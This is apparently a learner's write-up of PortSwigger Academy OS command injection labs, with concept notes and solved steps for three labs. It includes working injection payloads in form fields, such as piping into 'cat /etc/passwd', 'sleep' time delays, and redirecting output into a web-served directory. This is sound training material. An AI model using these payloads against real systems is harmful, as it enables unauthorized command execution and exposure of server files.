# OS Command Injection — PortSwigger Web Security Academy

![OS command injection](images/overview/command-injection.png)

﷽

## Concept

Behind the innocent stock checker, a shell prompt is patiently waiting. The app types its command, staples your input into the middle of the line, and presses enter. Here is the part that matters: the shell reads the entire line the same way, instruction after instruction, and cannot tell the app's words from yours. `|whoami` is not data anymore — it is the next sentence, spoken in the server's own voice with the server's own privileges.

- **Visible injection** is the loud case: `|cat /etc/passwd` runs, and its output flows straight back into the page like it belonged there.
- **Blind by time** listens instead of looking. Nothing returns, but `||sleep 10||` makes the page wait ten seconds — a stopwatch becomes the oracle that confirms your command ran.
- **Blind by redirect** writes the answer somewhere readable: `whoami>/var/www/images/imoon07.txt` leaves the output in a file the web server will happily hand back through the normal image endpoint.
- **Blind out-of-band** has the command phone home to a server you control, because silence on the page is the only thing left to break.
- **Fix:** never let user input anywhere near a shell command line. Call APIs that don't spawn a shell, validate what must pass, and run everything with the least privilege going.

---

<details>
<summary>1. OS command injection, simple case</summary>

**What I did:**

1. Navigate to product page, click "Check stock".
2. Intercept in Burp: `POST /product/stock` with `productId=2&storeId=1`.
3. Test injection: `storeId=1|` → syntax error confirms shell execution.
4. Inject `storeId=1|cat /etc/passwd` → returns user list.
5. For solution: `storeId=1|whoami` → returns `academy`.
6. Submit `academy` to complete the lab.

**Why it worked:** `productId`/`storeId` are interpolated into a shell command and the raw result is returned, so `|` chains a second command whose result becomes the response.

**Screenshots:**

![Product page — stock check](images/01-os-command-injection-simple-case/01-product-page-stock-check.png)

![Burp Suite — normal stock check request/response](images/01-os-command-injection-simple-case/02-burp-stock-request-response.png)

![Burp Suite — test pipe character syntax error](images/01-os-command-injection-simple-case/03-test-pipe-character-syntax-error.png)

![Burp Suite — command injection reading /etc/passwd](images/01-os-command-injection-simple-case/04-command-injection-etc-passwd.png)

![whoami returns academy](images/01-os-command-injection-simple-case/05-completed.png)

![Product page overview](images/01-os-command-injection-simple-case/06-product-page-overview.png)

</details>

---

<details>
<summary>2. Blind OS command injection with time delays</summary>

**What I did:**

1. Open feedback page, fill form, submit normally.
2. Intercept in Burp: `POST /feedback/submit` with `email=iMoon07@portswigger.com`.
3. Test injection: `email=iMoon07@portswigger.com||sleep 10||`. Response takes ~10 seconds.
4. Confirm with spaced payload: `email=iMoon07@portswigger.com|| sleep 10 ||`. Same 10s delay.

**Why it worked:** nothing is returned (blind), but `sleep 10` makes execution observable through response time. Burp showed `10.195 millis`.

**Screenshots:**

![Feedback page](images/02-blind-time-delays/01-feedback-page.png)

![Burp Suite — normal feedback submit](images/02-blind-time-delays/02-burp-normal-feedback-submit.png)

![Burp Suite — test injection with sleep 10](images/02-blind-time-delays/03-test-injection-sleep-10.png)

![Burp Suite — test injection with spaced sleep 10](images/02-blind-time-delays/04-test-injection-sleep-10-spaced.png)

![Burp Suite — response showing 10 sec delay](images/02-blind-time-delays/05-response-10-sec-delay.png)

![Lab completed](images/02-blind-time-delays/06-completed.png)

</details>

---

<details>
<summary>3. Blind OS command injection with output redirection</summary>

**What I did:**

1. Open feedback page, submit normally. Intercept in Burp: `POST /feedback/submit`.
2. Confirm blind RCE with time delay: `email=test@test.com||sleep 10||`. 10.232s delay.
3. Find writable path: use Repeater to GET `/image?filename=21.jpg`. Confirms `/var/www/images/` accessible.
4. Redirect `whoami` into a file: `email=test@portswigger.com||whoami>/var/www/images/imoon07.txt||`.
5. Read back the file: `GET /image?filename=imoon07.txt` → returns `peter-rSjPiz`.
6. Inject cat /etc/passwd redirection: `email=test@portswigger.com||cat /etc/passwd>/var/www/images/imoon07.txt||`.
7. Read back: `GET /image?filename=imoon07.txt` → full `/etc/passwd` contents.
8. Submit `peter-rSjPiz` as answer to complete lab.

**Why it worked:** the blind result was not lost. `>` wrote it into the web-served `/var/www/images/` folder, turning a blind channel into a readable one through the existing image endpoint.

**Screenshots:**

![Feedback page](images/03-blind-output-redirection/01-feedback-page.png)

![Burp Suite — normal feedback submit](images/03-blind-output-redirection/02-burp-normal-feedback-submit.png)

![Burp Suite — test injection with sleep 10](images/03-blind-output-redirection/03-test-injection-sleep-10.png)

![Burp Suite — test injection sleep 10 v2](images/03-blind-output-redirection/04-test-injection-sleep-10-v2.png)

![Burp Suite — response 10 sec delay](images/03-blind-output-redirection/05-response-10-sec-delay.png)

![Burp Suite — GET existing image 21.jpg to find path](images/03-blind-output-redirection/06-injection-whoami-redirect.png)

![Burp Suite — inject whoami redirect to imoon07.txt](images/03-blind-output-redirection/07-get-redirected-output-whoami.png)

![Browser — GET imoon07.txt returns whoami result](images/03-blind-output-redirection/08-injection-cat-etc-passwd-redirect.png)

![Burp Suite — inject cat /etc/passwd redirect to imoon07.txt](images/03-blind-output-redirection/09-get-redirected-etc-passwd.png)

![Browser — GET imoon07.txt returns full passwd](images/03-blind-output-redirection/10-completed.png)

![Burp Suite — whoami request detail](images/03-blind-output-redirection/11-burp-whoami-request.png)

![Burp Suite — cat /etc/passwd request detail](images/03-blind-output-redirection/12-burp-cat-etc-passwd-request.png)

![Lab completed confirmation](images/03-blind-output-redirection/13-completed-confirmation.png)

</details>

---

<details>
<summary>4. Blind OS command injection with out-of-band interaction</summary>

Status: Todo (not done yet).

Screenshots: none yet.

</details>

---

<details>
<summary>5. Blind OS command injection with out-of-band data exfiltration</summary>

Status: Todo (not done yet).

Screenshots: none yet.

</details>
